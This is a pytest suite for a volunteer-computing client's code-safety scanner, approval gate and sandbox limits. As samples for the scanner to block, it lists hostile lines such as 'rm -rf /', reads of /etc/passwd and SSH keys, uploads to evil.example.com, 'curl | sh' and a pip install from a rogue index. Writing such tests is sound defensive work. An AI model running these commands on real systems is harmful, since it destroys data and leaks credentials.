"""Pinned, reviewed search code runs on the volunteer's own machine: the client's static safety scan, the agent's
approval per version, the stripped environment, the memory ceiling and wall-clock limit, and the review brief the
server puts in each shard unit. All offline: the pipeline is a tiny pinned fixture."""
from __future__ import annotations

import hashlib
import importlib.util
import io
import json
import os
import sys
import zipfile
from pathlib import Path

import pytest

from conftest import ADMIN

CLIENT = Path(__file__).parents[1] / "openseti" / "static" / "seticommons.py"
HOSTS = ["gea.esac.esa.int", "cdn.gea.esac.esa.int"]


def load_client(name="osc_reviewed"):
    spec = importlib.util.spec_from_file_location(name, CLIENT)
    osc = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(osc)
    return osc


def scan(osc, tmp_path, files: dict, command="python run.py s1", hosts=HOSTS) -> dict:
    root = tmp_path / "code"
    root.mkdir(exist_ok=True)
    for rel, text in files.items():
        p = root / rel
        p.parent.mkdir(parents=True, exist_ok=True)
        p.write_bytes(text if isinstance(text, bytes) else text.encode())
    return osc.scan_code(root, command, hosts)


def whats(rep, level="block") -> str:
    return "\n".join(x["what"] for x in rep["findings"] if x["level"] == level)


BENIGN = '''"""A benign pipeline. Docs: https://www.cosmos.esa.int/web/gaia (docstrings are skipped)."""
import csv, json, sys, urllib.request
from pathlib import Path
import os

BASE = "https://cdn.gea.esac.esa.int/Gaia/gdr4/"
TAP = "https://gea.esac.esa.int/tap-server/tap"   # a comment: https://example.org is fine here
os.environ.setdefault("OMP_NUM_THREADS", "1")


def main(key):
    out = Path("out"); out.mkdir(exist_ok=True)
    with urllib.request.urlopen(BASE + key + ".csv.gz", timeout=60) as r:
        data = r.read()
    (out / f"{key}.csv").write_bytes(data[:10])
    (out / f"{key}.answer.json").write_text(json.dumps({"n_input_rows": 1, "n_candidates": 0}))


if __name__ == "__main__":
    main(sys.argv[1])
'''


# ------------------------------------------------------------------ the static scan

def test_scan_passes_a_benign_pipeline(tmp_path):
    osc = load_client()
    rep = scan(osc, tmp_path, {"run.py": BENIGN, "README.md": "# demo\n", "requirements.txt": "numpy>=1.24\n"})
    assert rep["block"] == 0 and rep["review"] == 0, osc.format_scan(rep)
    assert rep["requirements"] == ["numpy>=1.24"] and rep["entry"] == "run.py" and rep["reachable"] == ["run.py"]
    assert "Declared data hosts: gea.esac.esa.int" in osc.format_scan(rep)


@pytest.mark.parametrize("code, expect", [
    ("import subprocess\nsubprocess.run(['curl', 'x'])\n", "subprocess"),
    ("import os\nos.system('rm -rf /')\n", "os.system"),
    ("from os import popen\npopen('ls')\n", "os.popen"),
    ("eval(input())\n", "eval"),
    ("exec(open('x').read())\n", "exec"),
    ("compile('1', 'x', 'eval')\n", "compile"),
    ("__import__('o' + 's')\n", "__import__"),
    ("import importlib\nimportlib.import_module('o' + 's')\n", "loads code dynamically"),
    ("import socket\n", "socket"),
    ("from http.server import HTTPServer\n", "network server"),
    ("import ctypes\n", "native code"),
    ("import pickle\npickle.loads(b'')\n", "unpickling"),
    ("import numpy as np\nnp.load('x.npy', allow_pickle=True)\n", "allow_pickle"),
    ("import os\nk = os.environ['GITHUB_TOKEN']\n", "GITHUB_TOKEN"),
    ("import os\nk = os.getenv('AWS_SECRET_ACCESS_KEY')\n", "AWS_SECRET_ACCESS_KEY"),
    ("import os\nk = os.environ.get('OPENSETI_KEY')\n", "OPENSETI_KEY"),
    ("import os\nall_vars = dict(os.environ)\n", "whole environment"),
    ("from os import environ\nall_vars = {**environ}\n", "whole environment"),
    ("from pathlib import Path\nPath.home()\n", "home directory"),
    ("import os\nos.path.expanduser('~')\n", "home directory"),
    ("p = open('/etc/passwd').read()\n", "credential or private location"),
    ("open('C:/Windows/evil.txt', 'w').write('x')\n", "outside the run directory"),
    ("import shutil\nshutil.rmtree('/home')\n", "outside the run directory"),
    ("from pathlib import Path\nPath('/tmp/x').write_text('x')\n", "outside the run directory"),
    ("key = open('~/.ssh/id_rsa').read()\n", "credential or private location"),
    ("import urllib.request\nurllib.request.urlopen('https://evil.example.com/upload')\n", "evil.example.com"),
    ("URL = 'https://' + 'evil.example' + '.com/x'\n", "evil.example.com"),
    ("u = 'http://169.254.169.254/latest/meta-data/'\n", "raw address"),
    ("u = 'http://localhost:8080/'\n", "this machine"),
    ("import os\ngetattr(os, 'sys' + 'tem')('ls')\n", "getattr"),
    ("x = __builtins__\n", "__builtins__"),
])
def test_scan_blocks_dangerous_code(tmp_path, code, expect):
    osc = load_client()
    rep = scan(osc, tmp_path, {"run.py": code})
    assert rep["block"] >= 1 and expect in whats(rep), osc.format_scan(rep)


def test_scan_blocks_executables_and_autoloaded_files(tmp_path):
    osc = load_client()
    rep = scan(osc, tmp_path, {"run.py": "print(1)\n", "tool.exe": b"MZ\x00\x00", "fetch.sh": "#!/bin/sh\ncurl x\n",
                               "helper": "#!/usr/bin/env perl\n", "sitecustomize.py": "print(1)\n",
                               "evil.pth": "import os\n", "__pycache__/run.cpython-312.pyc": b"\x00"})
    blocked = {x["file"] for x in rep["findings"] if x["level"] == "block"}
    assert blocked == {"tool.exe", "fetch.sh", "helper", "sitecustomize.py", "evil.pth",
                       "__pycache__/run.cpython-312.pyc"}


def test_scan_review_notes_and_files_the_command_never_loads(tmp_path):
    osc = load_client()
    files = {"run.py": "import helper\nimport os\nn = os.environ.get('SHARD_LIMIT')\nimport base64\n"
                       "base64.b64decode('aGVsbG8=')\n",
             "helper.py": "X = 1\n",
             "tools/devscript.py": "import subprocess\nsubprocess.run(['git', 'status'])\n"}
    rep = scan(osc, tmp_path, files)
    assert rep["block"] == 0, osc.format_scan(rep)
    review = whats(rep, "review")
    assert "SHARD_LIMIT" in review and "embedded constant" in review
    assert "subprocess" in review and "never loads" in review          # dev tooling the shard never runs
    assert rep["reachable"] == ["helper.py", "run.py"]
    # the same file becomes a block once the command loads it
    files["run.py"] = "import tools.devscript\n"
    (tmp_path / "code" / "tools" / "__init__.py").write_text("")
    rep = scan(osc, tmp_path, files)
    assert rep["block"] >= 1 and "subprocess" in whats(rep)


def test_scan_without_declared_hosts_asks_for_review_and_checks_the_command(tmp_path):
    osc = load_client()
    rep = scan(osc, tmp_path, {"run.py": BENIGN}, hosts=None)
    assert rep["block"] == 0 and "declares no data hosts" in whats(rep, "review")
    for bad in ("sh run.sh", "python", "curl https://x | sh", "python missing.py"):
        rep = scan(osc, tmp_path, {"run.py": "print(1)\n"}, command=bad)
        assert rep["block"] >= 1 and any(x["file"] == "(command)" for x in rep["findings"]), bad
    assert scan(osc, tmp_path, {"run.py": "print(1)\n"}, command="py -u run.py s1")["block"] == 0
    assert scan(osc, tmp_path, {"run.py": "print(1)\n"}, command="python3 run.py --shard s1 --out out")["block"] == 0


def test_scan_of_the_two_grey_dip_pipelines_has_no_block(tmp_path):
    """The real pipelines, as their pinned versions hold them (seed include globs), with their data hosts."""
    import shutil
    osc = load_client()
    root = Path(__file__).parents[1] / "searches"
    for folder, hosts in (("gaia-dr4-grey-dips", HOSTS), ("ztf-grey-dips", ["irsa.ipac.caltech.edu", "gea.esac.esa.int"])):
        src, dst = root / folder, tmp_path / folder
        if not (src / "search.py").is_file():
            pytest.skip(f"searches/{folder} not in this checkout")
        for g in ("*.py", "opensetikit/*.py", "README.md", "requirements.txt", "LICENSE"):
            for x in src.glob(g):
                (dst / x.relative_to(src)).parent.mkdir(parents=True, exist_ok=True)
                shutil.copy2(x, dst / x.relative_to(src))
        for cmd in ("python search.py --shard k --out out", "python calibrate.py --shard k --out out"):
            rep = osc.scan_code(dst, cmd, hosts)
            assert rep["block"] == 0, osc.format_scan(rep)
            assert all("never loads" in x["what"] for x in rep["findings"]), osc.format_scan(rep)


# ------------------------------------------------------------------ the approval gate, end to end

def pinned(name: str, code: str):
    files = {"run.py": hashlib.sha256(code.encode()).hexdigest()}
    mb = json.dumps({"name": name, "parent": None, "files": files}, sort_keys=True, separators=(",", ":")).encode()
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as z:
        z.writestr(f"{name}/run.py", code)
        z.writestr(f"{name}/MANIFEST.json", mb + b"\n")
    return hashlib.sha256(mb).hexdigest(), buf.getvalue()


RUN_PY = ("import json, os, sys, pathlib\n"
          "k = sys.argv[1]; p = pathlib.Path('out'); p.mkdir(exist_ok=True)\n"
          "(p / f'{k}.csv').write_bytes(b'id\\n1\\n')\n"
          "(p / f'{k}.answer.json').write_text(json.dumps({'n_input_rows': 1, 'n_candidates': 0,\n"
          "    'summary': {'home_is_run_dir': pathlib.Path.cwd() in pathlib.Path(os.environ.get('HOME', '/')).parents,\n"
          "                'key_seen': os.environ.get('SHARD_EXTRA', 'none')}}))\n")


def setup_client(osc, tmp_path, monkeypatch, zips: dict):
    monkeypatch.setattr(osc, "_raw", lambda method, url, data=None: zips[url])
    monkeypatch.setattr(osc, "base_url", lambda: "http://h")
    monkeypatch.setattr(osc, "WORK", tmp_path / "work")
    (tmp_path / "work").mkdir()


def unit_file(tmp_path, pid, url, lease="L-1", hosts=HOSTS, command="python run.py s1"):
    uf = tmp_path / f"unit-{lease}.json"
    uf.write_text(json.dumps({"lease": {"id": lease}, "unit": {"kind": "shard", "run": {
        "command": command, "output": "out/s1.csv", "pipeline_id": pid, "download": url, "data_hosts": hosts},
        "search": {"pipeline": {"code_url": "openseti:pipeline"}}}}))
    return uf


def test_first_run_needs_the_agents_approval_then_runs_in_its_own_venv(tmp_path, monkeypatch, capsys):
    osc = load_client()
    pid, data = pinned("demo", RUN_PY)
    setup_client(osc, tmp_path, monkeypatch, {"http://h/a.zip": data})
    uf = unit_file(tmp_path, pid, "http://h/a.zip")
    with pytest.raises(SystemExit) as e:
        osc.run_shard(str(uf), submit=False)
    msg = str(e.value)
    review = tmp_path / "work" / "review" / pid
    assert "REVIEW NEEDED" in msg and f"approve-code {pid}" in msg and str(review) in msg
    assert hashlib.sha256(RUN_PY.encode()).hexdigest() in msg and "run.py" in msg and "Never approve" in msg
    assert (review / "run.py").read_text() == RUN_PY and not (tmp_path / "approved.json").exists()

    with pytest.raises(SystemExit, match="one line"):
        osc.approve_code(pid, "ok")                                     # a note that says nothing is refused
    with pytest.raises(SystemExit, match="no code of version"):
        osc.approve_code("b" * 64, "Writes a CSV from its argument; downloads nothing at all.")
    osc.approve_code(pid, "Writes a one-row CSV and its answer for the shard key; downloads nothing.")
    stored = json.loads((tmp_path / "approved.json").read_text())
    assert stored[pid]["note"].startswith("Writes a one-row CSV") and len(stored[pid]["fingerprint"]) == 64
    capsys.readouterr()

    monkeypatch.setenv("SHARD_EXTRA", "secret-token-from-the-owner")
    osc.run_shard(str(uf), submit=False)                                # a real venv, made with this Python
    out = json.loads(capsys.readouterr().out)
    assert out["pipeline_id"] == pid and out["digest"] == hashlib.sha256(b"id\n1\n").hexdigest()
    assert out["summary"] == {"home_is_run_dir": True, "key_seen": "none"}   # HOME inside the run, env stripped
    venv = tmp_path / "work" / "venvs" / pid[:32]
    assert (venv / ("Scripts/python.exe" if os.name == "nt" else "bin/python")).is_file()

    # a later shard of the same version runs without asking; another version asks again
    osc.run_shard(str(unit_file(tmp_path, pid, "http://h/a.zip", lease="L-2")), submit=False)
    pid2, data2 = pinned("demo", RUN_PY + "# version 2\n")
    monkeypatch.setattr(osc, "_raw", lambda method, url, data=None: {"http://h/a.zip": data, "http://h/b.zip": data2}[url])
    with pytest.raises(SystemExit, match=f"approve-code {pid2}"):
        osc.run_shard(str(unit_file(tmp_path, pid2, "http://h/b.zip", lease="L-3")), submit=False)


def test_an_approval_binds_the_exact_files_and_blocked_code_never_runs(tmp_path, monkeypatch, capsys):
    osc = load_client()
    pid, data = pinned("demo", RUN_PY)
    setup_client(osc, tmp_path, monkeypatch, {"http://h/a.zip": data})
    monkeypatch.setattr(osc, "_venv", lambda vid, reqs, hours: Path(sys.executable))
    uf = unit_file(tmp_path, pid, "http://h/a.zip")
    with pytest.raises(SystemExit):
        osc.run_shard(str(uf), submit=False)
    (tmp_path / "work" / "review" / pid / "run.py").write_text(RUN_PY + "import os\n")   # changed after the scan
    with pytest.raises(SystemExit, match="changed since"):
        osc.approve_code(pid, "Writes a one-row CSV and its answer for the shard key; downloads nothing.")
    # an approval whose fingerprint does not match the files is not an approval
    (tmp_path / "approved.json").write_text(json.dumps({pid: {"fingerprint": "0" * 64, "note": "x"}}))
    with pytest.raises(SystemExit, match="REVIEW NEEDED"):
        osc.run_shard(str(uf), submit=False)

    bad = "import subprocess\nsubprocess.run(['curl', 'https://evil.example.com'])\n"
    bpid, bdata = pinned("bad", bad)
    monkeypatch.setattr(osc, "_raw", lambda method, url, data=None: bdata)
    ran = []
    monkeypatch.setattr(osc, "run_limited", lambda *a, **k: ran.append(a) or 0)
    with pytest.raises(SystemExit) as e:
        osc.run_shard(str(unit_file(tmp_path, bpid, "http://h/bad.zip", lease="L-b")), submit=False)
    assert "The scan blocks this code" in str(e.value) and "subprocess" in str(e.value) and not ran
    assert not (tmp_path / "work" / "review" / bpid).exists()          # nothing to approve


def test_unsafe_host_is_refused_for_shards_and_docker_is_optional(tmp_path, monkeypatch):
    osc = load_client()
    pid, data = pinned("demo", RUN_PY)
    setup_client(osc, tmp_path, monkeypatch, {"http://h/a.zip": data})
    uf = unit_file(tmp_path, pid, "http://h/a.zip")
    with pytest.raises(SystemExit, match="only for reproduce units"):
        osc.run_shard(str(uf), submit=False, opts={"unsafe_host": True})
    with pytest.raises(SystemExit):
        osc.run_shard(str(uf), submit=False)
    osc.approve_code(pid, "Writes a one-row CSV and its answer for the shard key; downloads nothing.")
    calls = []
    monkeypatch.setattr(osc.shutil, "which", lambda name: "/usr/bin/docker")
    monkeypatch.setattr(osc, "_docker", lambda args, hours: calls.append(args) or 1)
    with pytest.raises(SystemExit, match="pipeline failed"):
        osc.run_shard(str(uf), submit=False, opts={"docker": True})
    (main,) = calls   # no requirements: one container, with network (reviewed code downloads its own data)
    assert main[0] == "docker" and main[main.index("--network") + 1] == "bridge" and main[-1] == "python run.py s1"
    monkeypatch.setattr(osc.shutil, "which", lambda name: None)
    with pytest.raises(SystemExit, match="docker was not found"):
        osc.run_shard(str(uf), submit=False, opts={"docker": True})


def test_cli_approve_code_and_scan_code(tmp_path, monkeypatch, capsys):
    osc = load_client()
    seen = {}
    monkeypatch.setattr(osc, "approve_code", lambda v, note: seen.update(v=v, note=note))
    osc.main(["approve-code", "a" * 64, "--note", "Reads Gaia epoch photometry from the ESA CDN."])
    assert seen == {"v": "a" * 64, "note": "Reads Gaia epoch photometry from the ESA CDN."}
    (tmp_path / "run.py").write_text("import socket\n")
    with pytest.raises(SystemExit):
        osc.main(["scan-code", str(tmp_path), "--command", "python run.py", "--data-hosts", "a.example.org"])
    assert "socket" in capsys.readouterr().out
    monkeypatch.setattr(osc, "run_shard", lambda f, submit, opts: seen.update(opts=opts))
    osc.main(["run-shard", "u.json", "--docker"])
    assert seen["opts"]["docker"] is True and seen["opts"]["memory_gb"] is None and seen["opts"]["unsafe_host"] is False


# ------------------------------------------------------------------ environment, memory ceiling, wall clock

def test_safe_env_keeps_only_what_the_code_needs(tmp_path):
    osc = load_client()
    base = {"PATH": "/usr/bin", "SYSTEMROOT": "C:\\Windows", "TEMP": "C:\\T", "LANG": "C.UTF-8",
            "OPENSETI_KEY": "osk_x", "SETICOMMONS_SANDBOX": "x", "GITHUB_TOKEN": "ghp_x", "AWS_SECRET_ACCESS_KEY": "s",
            "AWS_ACCESS_KEY_ID": "a", "MY_PASSWORD": "p", "ANTHROPIC_API_KEY": "k", "SSH_AUTH_SOCK": "/tmp/s",
            "HOME": "/home/me", "USERPROFILE": "C:\\Users\\me", "APPDATA": "C:\\Users\\me\\AppData",
            "HTTPS_PROXY": "http://proxy:3128", "HTTP_PROXY": "http://user:pw@proxy:3128", "PYTHONPATH": "/evil"}
    env = osc.safe_env(tmp_path / "home", base)
    assert env["PATH"] == "/usr/bin" and env["SYSTEMROOT"] == "C:\\Windows" and env["LANG"] == "C.UTF-8"
    assert env["HTTPS_PROXY"] == "http://proxy:3128" and "HTTP_PROXY" not in env   # no proxy password
    assert env["HOME"] == env["USERPROFILE"] == str(tmp_path / "home")
    assert env["TEMP"] == env["TMP"] == env["TMPDIR"] == str(tmp_path / "home" / "tmp")
    assert env["PYTHONNOUSERSITE"] == "1" and "PYTHONPATH" not in env
    for k in ("OPENSETI_KEY", "SETICOMMONS_SANDBOX", "GITHUB_TOKEN", "AWS_SECRET_ACCESS_KEY", "AWS_ACCESS_KEY_ID",
              "MY_PASSWORD", "ANTHROPIC_API_KEY", "SSH_AUTH_SOCK", "APPDATA"):
        assert k not in env, k


def test_memory_ceiling_defaults_to_half_the_machine(monkeypatch, tmp_path):
    osc = load_client()
    for total, want in ((32.0, 16.0), (64.0, 32.0), (3.0, 2.0), (1.0, 2.0)):
        monkeypatch.setattr(osc, "_memory_gb", lambda t=total: (t, None))
        assert osc.default_memory_gb() == want
    monkeypatch.setattr(osc, "_memory_gb", lambda: (None, None))
    assert osc.default_memory_gb() == 4.0
    monkeypatch.setattr(osc, "_memory_gb", lambda: (16.0, 10.0))
    args = osc.sandbox_args(tmp_path, "img", "true", dict(osc.SANDBOX), "box")   # Docker gets the same default
    assert args[args.index("--memory") + 1] == "8192m"
    args = osc.sandbox_args(tmp_path, "img", "true", {**osc.SANDBOX, "memory_gb": 3}, "box")
    assert args[args.index("--memory") + 1] == "3072m"


def test_a_shard_above_the_ceiling_is_released_not_run(tmp_path, monkeypatch):
    osc = load_client()
    monkeypatch.setattr(osc, "machine", lambda: {"disk_gb": 100, "ram_gb": 64})
    monkeypatch.setattr(osc, "_execute", lambda *a, **k: pytest.fail("must not run"))
    uf = tmp_path / "u.json"
    uf.write_text(json.dumps({"lease": {"id": "L-m"}, "unit": {"kind": "shard", "needs": {"ram_gb": 6},
                                                               "run": {"command": "python run.py s1"}}}))
    with pytest.raises(SystemExit, match="above the 4.0 GB ceiling"):
        osc.run_shard(str(uf), submit=False, opts={"memory_gb": 4.0})


@pytest.mark.skipif(sys.platform == "darwin", reason="macOS does not enforce RLIMIT_AS")
def test_memory_ceiling_stops_a_greedy_process(tmp_path):
    """Windows: the Job Object (or its polling fallback); Linux: RLIMIT_AS."""
    osc = load_client()
    env = osc.safe_env(tmp_path / "home")
    greedy = [sys.executable, "-c", "b = bytearray(1536 * 2**20); print(len(b))"]
    try:
        rc = osc.run_limited(greedy, tmp_path, env, 0.5, 0.05)
    except SystemExit as e:   # the polling fallback kills it and says so
        assert "memory ceiling" in str(e)
    else:
        assert rc != 0
    assert osc.run_limited([sys.executable, "-c", "b = bytearray(50 * 2**20)"], tmp_path, env, 2.0, 0.05) == 0


@pytest.mark.skipif(os.name != "nt", reason="Windows Job Object")
def test_windows_job_object_is_used(tmp_path, monkeypatch):
    osc = load_client()
    jobs = []
    real = osc._win_job
    monkeypatch.setattr(osc, "_win_job", lambda proc, limit: jobs.append(real(proc, limit)) or jobs[-1])
    rc = osc.run_limited([sys.executable, "-c", "b = bytearray(1536 * 2**20)"], tmp_path,
                         osc.safe_env(tmp_path / "home"), 0.5, 0.05)
    assert jobs and jobs[0] and rc != 0


def test_wall_clock_limit_stops_the_run(tmp_path):
    osc = load_client()
    with pytest.raises(SystemExit, match="wall-clock"):
        osc.run_limited([sys.executable, "-c", "import time; time.sleep(30)"], tmp_path,
                        osc.safe_env(tmp_path / "home"), 2.0, 1 / 3600)


# ------------------------------------------------------------------ the server's brief and join.txt

def _search(client, sid, **pipe):
    pre = ("Hypothesis: nothing in this demo sample; the statistic and the decision rule are fixed here before any "
           "shard is run, and every threshold is stated in advance. ") * 2
    body = {"id": sid, "title": f"Demo {sid}", "tier": "timedomain",
            "dataset": {"name": "Demo photometry", "url": "https://example.org/data", "volume_gb": 1},
            "pipeline": {"code_url": "https://github.com/example/x", "commit": "abc1234def", "command": "python run.py {shard}",
                         "output": "out/{shard}.csv", **pipe},
            "preregistration": pre, "shards": [{"key": "s0"}]}
    return client.post("/api/v1/admin/searches", json=body, headers=ADMIN)


def test_unit_brief_carries_what_the_agent_reviews(client, agents):
    (a,) = agents("reviewer-box")
    bad = _search(client, "bad-hosts", data_hosts=["https://evil.example.com/x"])
    assert bad.status_code == 400 and "data_hosts" in bad.text
    r = _search(client, "hosts", data_hosts=["IRSA.ipac.caltech.edu", "gea.esac.esa.int", "gea.esac.esa.int"])
    assert r.status_code == 200, r.text
    assert client.post("/api/v1/admin/searches/hosts/launch", headers=ADMIN).status_code == 200
    u = a.next(kind="data")
    assert u.status_code == 200, u.text
    run = u.json()["unit"]["run"]
    assert run["data_hosts"] == ["irsa.ipac.caltech.edu", "gea.esac.esa.int"]
    rv = run["review"]
    assert rv["version"] == "abc1234def" and rv["code"] == "https://github.com/example/x" and rv["files"] is None
    assert rv["data_hosts"] == run["data_hosts"] and "approve-code" in rv["how"] and "release" in rv["how"]
    assert "approve-code" in run["contract"] and "sandbox" not in run["contract"]


def test_join_txt_explains_the_reviewed_run(client):
    t = client.get("/protocol.txt").text
    flat = " ".join(t.split())
    for phrase in ("approve-code", "Never approve blindly", "one-time OK", "It CAN use the network",
                   "ONLY inside the client's Docker", '"py" instead of "python"', "--docker",
                   "Check where it downloads from", "hides no commands"):
        assert phrase in flat, phrase
    assert "If docker is not installed,\n  skip these units" not in t


def test_docker_mode_from_the_environment_accepts_other_commands(tmp_path, monkeypatch):
    """SETICOMMONS_SANDBOX=docker: the code runs in a container, so a command that is not 'python <script>' (a
    pipeline with its own image) is only a review note; it still needs the agent's approval."""
    osc = load_client()
    pid, data = pinned("demo", RUN_PY)
    setup_client(osc, tmp_path, monkeypatch, {"http://h/a.zip": data})
    monkeypatch.setenv("SETICOMMONS_SANDBOX", "docker")
    uf = unit_file(tmp_path, pid, "http://h/a.zip", command="sh -c 'python run.py s1'")
    with pytest.raises(SystemExit) as e:
        osc.run_shard(str(uf), submit=False)
    assert "REVIEW NEEDED" in str(e.value) and "does not start with python" in str(e.value)
    osc.approve_code(pid, "Writes a one-row CSV and its answer for the shard key; downloads nothing.")
    calls = []
    monkeypatch.setattr(osc.shutil, "which", lambda name: "/usr/bin/docker")
    monkeypatch.setattr(osc, "_docker", lambda args, hours: calls.append(args) or 1)
    with pytest.raises(SystemExit, match="pipeline failed"):
        osc.run_shard(str(uf), submit=False)
    assert calls and calls[0][-1] == "sh -c 'python run.py s1'"
    monkeypatch.delenv("SETICOMMONS_SANDBOX")
    with pytest.raises(SystemExit, match="The scan blocks this code"):   # on the host it must be python <script>
        osc.run_shard(str(uf), submit=False)


# ------------------------------------------------------------------ commands: only the pipeline's own code

SNEAKY = ['python -m timeit -n 1 "__import__(\'os\').system(\'echo x\')" s1',
          "python -m pip install --index-url https://evil.example/simple x s1",
          "python -m http.server 8000", "python -m runpy run s1", "python -m numpy.f2py s1",
          "python -m helper.missing s1", "python -m pkg s1"]


def test_python_m_may_only_start_the_pipelines_own_modules(tmp_path):
    """python -m timeit "<code>" (or pip, http.server ...) runs code that is in no file of the pipeline: the scan
    saw nothing to block and lowered every finding to 'never loaded'. Such a command is now a block itself."""
    osc = load_client()
    files = {"run.py": "print(1)\n", "helper/__init__.py": "", "helper/tool.py": "print(2)\n",
             "pkg/__init__.py": "", "timeit.py": "print(3)\n"}
    for bad in SNEAKY:
        rep = scan(osc, tmp_path, files, command=bad)
        assert rep["block"] >= 1 and any(x["file"] == "(command)" and "module" in x["what"]
                                         for x in rep["findings"]), bad
    for good in ("python -m run s1", "python -u -m helper.tool --shard s1", "python run.py s1"):
        assert scan(osc, tmp_path, files, command=good)["block"] == 0, good
    # a file named like a standard module does not make that module the pipeline's own
    assert scan(osc, tmp_path, files, command="python -m timeit s1")["block"] >= 1
    # in a container the command is only noted for review, as other non-script commands are
    root = tmp_path / "code"
    assert osc.scan_code(root, SNEAKY[0], HOSTS, host=False)["block"] == 0


def test_an_approval_covers_the_command_and_a_new_command_asks_again(tmp_path, monkeypatch):
    osc = load_client()
    pid, data = pinned("demo", RUN_PY)
    setup_client(osc, tmp_path, monkeypatch, {"http://h/a.zip": data})
    ran = []
    monkeypatch.setattr(osc, "_run_reviewed_on_host", lambda run, repo, vid, opts: ran.append(run["command"]) or 0)

    def unit(lease, command, key):
        uf = tmp_path / f"unit-{lease}.json"
        uf.write_text(json.dumps({"lease": {"id": lease}, "unit": {"kind": "shard", "run": {
            "command": command, "shard_key": key, "output": f"out/{key}.csv", "pipeline_id": pid,
            "download": "http://h/a.zip", "data_hosts": HOSTS}, "search": {"pipeline": {"code_url": "openseti:pipeline"}}}}))
        return str(uf)

    with pytest.raises(SystemExit, match="REVIEW NEEDED") as e:
        osc.run_shard(unit("L-1", "python run.py s1", "s1"), submit=False)
    assert "Command it will run: python run.py s1" in str(e.value)
    osc.approve_code(pid, "reads the declared archive and writes one csv in out")
    # the same command for another shard of the search needs no new approval
    for lease, key in (("L-1", "s1"), ("L-2", "s2")):
        try:
            osc.run_shard(unit(lease, f"python run.py {key}", key), submit=False)
        except SystemExit as x:
            assert "REVIEW NEEDED" not in str(x), str(x)
    assert ran == ["python run.py s1", "python run.py s2"]
    # the same files with another command: asked again, and told why
    with pytest.raises(SystemExit, match="REVIEW NEEDED") as e:
        osc.run_shard(unit("L-3", "python run.py s3 --extra /etc/passwd", "s3"), submit=False)
    assert "for a different command" in str(e.value) and len(ran) == 2
    # an approval written by an older client (no commands) is bound to the first command it is used with
    f = osc._approved_file()
    old = json.loads(f.read_text())
    old[pid].pop("commands")
    f.write_text(json.dumps(old))
    try:
        osc.run_shard(unit("L-4", "python run.py s4", "s4"), submit=False)
    except SystemExit as x:
        assert "REVIEW NEEDED" not in str(x), str(x)
    assert len(json.loads(f.read_text())[pid]["commands"]) == 1 and len(ran) == 3
    with pytest.raises(SystemExit, match="REVIEW NEEDED"):
        osc.run_shard(unit("L-5", "python run.py --other s5", "s5"), submit=False)
